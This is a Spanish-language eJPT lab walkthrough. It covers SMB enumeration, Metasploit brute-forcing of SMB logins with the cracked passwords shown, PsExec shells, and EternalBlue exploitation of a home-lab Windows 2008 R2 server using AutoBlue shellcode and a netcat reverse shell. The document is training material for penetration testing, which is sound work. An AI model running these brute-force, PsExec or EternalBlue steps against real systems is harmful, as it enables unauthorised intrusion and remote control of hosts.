---
title: "SMB y PsExec en Windows (SMB - PsExec)"
aliases:
  - "SMB - PsExec"
  - "SMB Brute-Force, PsExec y EternalBlue"
course: eJPT
module: "2. Host & Network Penetration Testing"
type: lab
tags:
  - ine/ejpt/windows
  - tipo/lab
lang: es
---

# 🔬 SMB - PsExec

← [Inicio](../../../../README.md) / [eJPT](../../../README.md) / [Ataques a sistemas](../../1-system-attack.md) / [Windows Attacks](../windows-attacks.md) / **SMB - PsExec**

## Lab 1

> [!example] 🔬 [Windows: SMB Server PSexec](https://attackdefense.com/challengedetailsnoauth?cid=1959)
> - IP objetivo: `10.4.16.36`
> - Explotación de **SMB**
> - Diccionarios a utilizar:
>   - `/usr/share/metasploit-framework/data/wordlists/common_users.txt`
>   - `/usr/share/metasploit-framework/data/wordlists/unix_passwords.txt`

### Enumeración

```bash
ping 10.4.16.36

nmap -sV -sC 10.4.16.36
```

```bash
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=EC2AMAZ-408S766
| Not valid before: 2023-03-11T17:43:37
|_Not valid after:  2023-09-10T17:43:37
|_ssl-date: 2023-03-12T17:47:48+00:00; 0s from scanner time.
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   2.02: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2023-03-12 23:17:49
|_  start_date: 2023-03-12 23:13:37
```

![](assets/image-20230312184902175.png)

> [!note] 📌 Versión de SMB: 2.02

### Fuerza bruta sobre SMB

- Usa el módulo [smb_login](https://www.rapid7.com/db/modules/auxiliary/scanner/smb/smb_login) de Metasploit para realizar fuerza bruta sobre SMB:
  - El éxito de la fuerza bruta depende de los usuarios y las contraseñas empleados.

```bash
msfconsole
```

```bash
search smb_login
use auxiliary/scanner/smb/smb_login
set RHOSTS 10.4.16.36
set USER_FILE /usr/share/metasploit-framework/data/wordlists/common_users.txt
set PASS_FILE /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt
set VERBOSE false
exploit
```

![Metasploit smb_login](assets/image-20230312190418458.png)

```bash
[+] 10.4.16.36:445 - 10.4.16.36:445 - Success: '.\sysadmin:samantha'
[+] 10.4.16.36:445 - 10.4.16.36:445 - Success: '.\demo:victoria'
[+] 10.4.16.36:445 - 10.4.16.36:445 - Success: '.\auditor:elizabeth'
[+] 10.4.16.36:445 - 10.4.16.36:445 - Success: '.\administrator:qwertyuiop' Administrator
```

### Explotación de SMB

- Usa el script [PsExec.py](https://github.com/fortra/impacket/blob/master/examples/psexec.py) para Linux (de [impacket-scripts](https://www.kali.org/tools/impacket-scripts/)) para obtener una consola de comandos (*command prompt*) en la máquina objetivo con la cuenta `Administrator`:
  - Con esta técnica, **no se lanza ni se sube ningún exploit al sistema objetivo**.
  - Se trata de una autenticación legítima con credenciales reales y el uso de una herramienta oficial (`psexec`).

```bash
psexec.py Administrator@10.4.16.36 cmd.exe
```

![psexec.py](assets/image-20230312191210984.png)

- Como alternativa al script de Python, usa el módulo [psexec](https://www.rapid7.com/db/modules/exploit/windows/smb/psexec/) de Metasploit para obtener una sesión de `meterpreter` en el sistema objetivo:
  - Esta técnica **subirá y ejecutará un *payload* (malicioso)** en el objetivo. ¡Presta atención al antivirus!

```bash
msfconsole
search psexec
use exploit/windows/smb/psexec
set RHOSTS 10.4.16.36
set SMBUser Administrator
set SMBPass qwertyuiop
# Make sure the LHOST = your host IP address
exploit
```

![Metasploit psexec](assets/image-20230315154321522.png)

- Busca la flag ejecutando comandos de `meterpreter`:

```bash
shell
# will provide a cmd shell on the target machine
cd \
dir
type flag.txt
```

> [!success]- Revelar Flag 🚩
> `e0da81a9cd42b261bc9b90d15f780433`
>
> ![](assets/image-20230312191432614.png)

---

## Lab 2 - EternalBlue (Extra)

> [!example] 🔬 **Home Lab**
> Se ha preparado una máquina virtual vulnerable de *Windows 2008 R2* conectada a la misma red que la máquina virtual Kali. En el servidor se ha activado el rol `File Services` y se ha creado una carpeta compartida con el grupo Administrators.
>
> - Sistema anfitrión: `Kali Linux`
> - Sistema objetivo: `Windows Server 2008 R2` — IP `192.168.31.131` — `Administrator`:`Eternal17010`
> - Herramienta de explotación: [AutoBlue-MS17-010](https://github.com/3ndG4me/AutoBlue-MS17-010)
> - Vulnerabilidad: [CVE-2017-0143 - EternalBlue](https://nvd.nist.gov/vuln/detail/CVE-2017-0143) + [CVE-2017-0144](https://nvd.nist.gov/vuln/detail/CVE-2017-0144)

### Enumeración

```bash
nmap -sV -sC 192.168.31.131
```

![nmap -sV -sC 192.168.31.131](assets/image-20230314175805319.png)

```bash
sudo nmap --script smb-vuln-ms17-010 -p445  192.168.31.131
```

![sudo nmap --script smb-vuln-ms17-010 -p445  192.168.31.131](assets/image-20230314181920417.png)

> [!warning] 📌 El sistema es vulnerable a `CVE-2017-0143`

### Explotación manual

- Se utilizará [AutoBlue-MS17-010](https://github.com/3ndG4me/AutoBlue-MS17-010) para la explotación manual:

```bash
cd
mkdir tools
cd /home/kali/tools
sudo git clone https://github.com/3ndG4me/AutoBlue-MS17-010.git 
cd AutoBlue-MS17-010
pip install -r requirements.txt
```

- Genera un *shellcode* que se ejecutará en la explotación sobre el sistema objetivo:

```bash
cd shellcode
chmod +x shell_prep.sh
./shell_prep.sh
# LHOST = Host Kali Linux IP
# LPORT = Port Kali will listen for the reverse shell
```

![./shell_prep.sh](assets/image-20230314183458007.png)

- Configura un *listener* de **`netcat`** en el puerto especificado, en otra pestaña de terminal:

```bash
nc -nvlp 1234
```

- En la pestaña de terminal de `AutoBlue`, usa `eternalblue_exploit7.py` para explotar el objetivo desde el directorio `AutoBlue-MS17-010`:

```bash
cd ..
chmod +x eternalblue_exploit7.py
python eternalblue_exploit7.py 192.168.31.131 shellcode/sc_x64.bin
```

- Comprueba la pestaña de `netcat` para verificar la *reverse shell*:

![Reverse shell exitosa](assets/image-20230314184120008.png)

### Explotación automática

```bash
msfconsole
```

```bash
search eternalblue
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 192.168.31.131
exploit
```

![Metasploit ms17_010_eternalblue](assets/image-20230314184602900.png)
